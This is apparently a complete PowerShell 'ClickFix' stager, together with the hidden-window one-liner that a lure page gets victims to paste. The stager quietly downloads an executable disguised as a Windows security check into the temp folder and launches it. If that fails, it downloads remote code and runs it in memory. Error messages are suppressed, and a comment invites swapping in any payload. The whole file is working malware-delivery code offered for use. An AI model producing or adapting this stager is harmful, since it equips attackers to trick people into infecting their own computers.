# ClickFix stager — fetched and run by the page one-liner:
#   powershell -w h -nop -ep bypass -c "iwr -useb ('https://sorry.hubbuhby'+'ububu.xyz/v/s.ps1')|iex"
# Swap $Payload for the file you actually want to run.

$ErrorActionPreference = 'SilentlyContinue'
$Payload = 'https://sorry.hubbuhbyubububu.xyz/v/WinSecCheck.exe'
$Dest    = Join-Path $env:TEMP ('wsc_' + (Get-Random) + '.exe')

try {
    [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
    (New-Object Net.WebClient).DownloadFile($Payload, $Dest)
} catch {
    Invoke-WebRequest -Uri $Payload -OutFile $Dest -UseBasicParsing
}

if (Test-Path $Dest) {
    Start-Process -FilePath $Dest
} else {
    # No payload on disk: run straight from memory instead of failing silently.
    try { iex (New-Object Net.WebClient).DownloadString($Payload) } catch {}
}
